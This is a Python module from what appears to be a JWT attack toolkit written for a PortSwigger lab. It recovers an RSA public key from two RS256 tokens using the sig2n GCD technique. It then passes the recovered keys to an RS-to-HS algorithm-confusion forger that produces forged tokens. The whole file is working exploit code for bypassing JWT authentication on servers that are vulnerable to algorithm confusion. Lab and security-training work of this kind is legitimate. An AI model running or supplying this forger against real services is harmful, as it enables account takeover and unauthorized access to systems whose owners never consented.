"""H. Algorithm confusion, NO exposed key (PortSwigger Lab 8).

The RSA public key is not published, so we RECOVER it from two RS256 tokens
signed by the same key (the classic sig2n / rsa_sign2n GCD technique), then run
the normal algorithm-confusion attack (module G) against each candidate key.

Math
----
For an RSA signature s over PKCS#1 v1.5 EMSA-encoded message m:
    s^e ≡ m (mod n)   =>   n | (s^e - m)
With two (s_i, m_i) pairs:
    n | gcd(s1^e - m1, s2^e - m2)
We don't know the modulus size, so we brute-force key length (em_len) and public
exponent e, strip small cofactors, and validate each candidate n by checking
    pow(s1, e, n) == m1 (mod n).

gmpy2 is used if installed (much faster big-int arithmetic); otherwise pure int.
"""
from __future__ import annotations

import hashlib
import math

from .. import keys as K
from ..jwt_codec import JWT, b64url_decode
from .base import Attack, Candidate, Context
from .g_algo_confusion import forge_from_public_keys

try:  # GMP makes s**e and gcd of ~16 MB integers near-instant
    import gmpy2  # type: ignore
    HAVE_GMP = True

    # Keep EVERYTHING as mpz in the hot path. Converting a ~16 MB integer between
    # Python int and GMP on every gcd is what makes a naive version take minutes.
    def _num(x):
        return gmpy2.mpz(x)

    def _gcd(a, b):
        return gmpy2.gcd(a, b)

    def _powmod(s, e, n):
        return gmpy2.powmod(s, e, n)
except Exception:  # noqa: BLE001
    HAVE_GMP = False

    def _num(x):
        return int(x)

    def _gcd(a, b):
        return math.gcd(int(a), int(b))

    def _powmod(s, e, n):
        return pow(int(s), int(e), int(n))


# DigestInfo prefix for SHA-256 (RS256)
_SHA256_DIGESTINFO = bytes.fromhex("3031300d060960864801650304020105000420")
_SMALL_PRIMES = [2, 3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53, 59, 61, 67, 71]


def _emsa_pkcs1v15_int(msg: bytes, em_len: int) -> int:
    digest = hashlib.sha256(msg).digest()
    t = _SHA256_DIGESTINFO + digest
    ps_len = em_len - len(t) - 3
    if ps_len < 8:
        raise ValueError("em_len too small")
    em = b"\x00\x01" + (b"\xff" * ps_len) + b"\x00" + t
    return int.from_bytes(em, "big")


def _strip_small_factors(n: int) -> int:
    for p in _SMALL_PRIMES:
        while n % p == 0:
            n //= p
    return n


def recover_moduli(token_a: str, token_b: str, ctx: Context,
                   key_bytes=(256, 384, 512, 128, 1024),
                   exponents=(3, 65537), allow_slow: bool = False) -> list[int]:
    ja, jb = JWT.parse(token_a), JWT.parse(token_b)
    # CRITICAL: hash the ORIGINAL signed bytes (header.payload as sent), NOT a
    # re-encoded copy — re-encoding can change JSON spacing and break the maths.
    msg_a = token_a.strip().rsplit(".", 1)[0].encode("ascii")
    msg_b = token_b.strip().rsplit(".", 1)[0].encode("ascii")
    s_a = _num(int.from_bytes(ja.signature, "big"))
    s_b = _num(int.from_bytes(jb.signature, "big"))

    candidates: set[int] = set()
    for e in exponents:
        # e=3 is trivial; e=65537 means a ~16 MB integer exponentiation that is
        # only practical with GMP. Skip it in pure Python unless forced.
        if e > 5 and not HAVE_GMP and not allow_slow:
            ctx.say(f"[sig2n] skipping e={e} — install gmpy2 for fast recovery "
                    "(or pass allow_slow=True to grind it in pure Python).")
            continue
        ctx.say(f"[sig2n] computing s^e for e={e} "
                f"({'GMP-accelerated' if HAVE_GMP else 'pure-Python, slow'})...")
        sae = s_a ** e
        sbe = s_b ** e
        for em_len in key_bytes:
            try:
                ma = _num(_emsa_pkcs1v15_int(msg_a, em_len))
                mb = _num(_emsa_pkcs1v15_int(msg_b, em_len))
            except ValueError:
                continue
            g = _gcd(sae - ma, sbe - mb)
            if g <= 1:
                continue
            n = _strip_small_factors(g)
            # sanity: modulus should be ~ em_len*8 bits and validate the congruence
            if int(n).bit_length() < (em_len * 8 - 16):
                continue
            if _powmod(s_a, e, n) == (ma % n) and _powmod(s_b, e, n) == (mb % n):
                ni = int(n)
                ctx.say(f"[sig2n] recovered modulus: {ni.bit_length()}-bit, e={e}")
                candidates.add((ni, e))  # type: ignore
    # dedupe by n
    seen = {}
    for n, e in candidates:  # type: ignore
        seen[n] = e
    return [(n, e) for n, e in seen.items()]  # type: ignore


class AlgoConfusionNoKey(Attack):
    name = "algo-confusion-no-key"
    description = "Recover RSA public key from two tokens (sig2n), then RS->HS confusion."

    def applicable(self, jwt: JWT, ctx: Context) -> bool:
        if not (jwt.alg.upper().startswith("RS") or jwt.alg == ""):
            return False
        # need a second token from the same key
        return len(ctx.extra_tokens) >= 1

    def forge(self, jwt: JWT, ctx: Context) -> list[Candidate]:
        token_a = jwt.raw or jwt.serialize()
        token_b = ctx.extra_tokens[0]
        if token_b.strip() == token_a.strip():
            ctx.say("[sig2n] second token identical to first; need two DIFFERENT tokens")
            return []
        pairs = recover_moduli(token_a, token_b, ctx)
        if not pairs:
            ctx.say("[sig2n] could not recover a modulus (try more/other token pairs)")
            return []
        pub_keys = [K.rsa_public_from_nums(n, e) for (n, e) in pairs]
        return forge_from_public_keys(pub_keys, jwt, ctx, self.name)
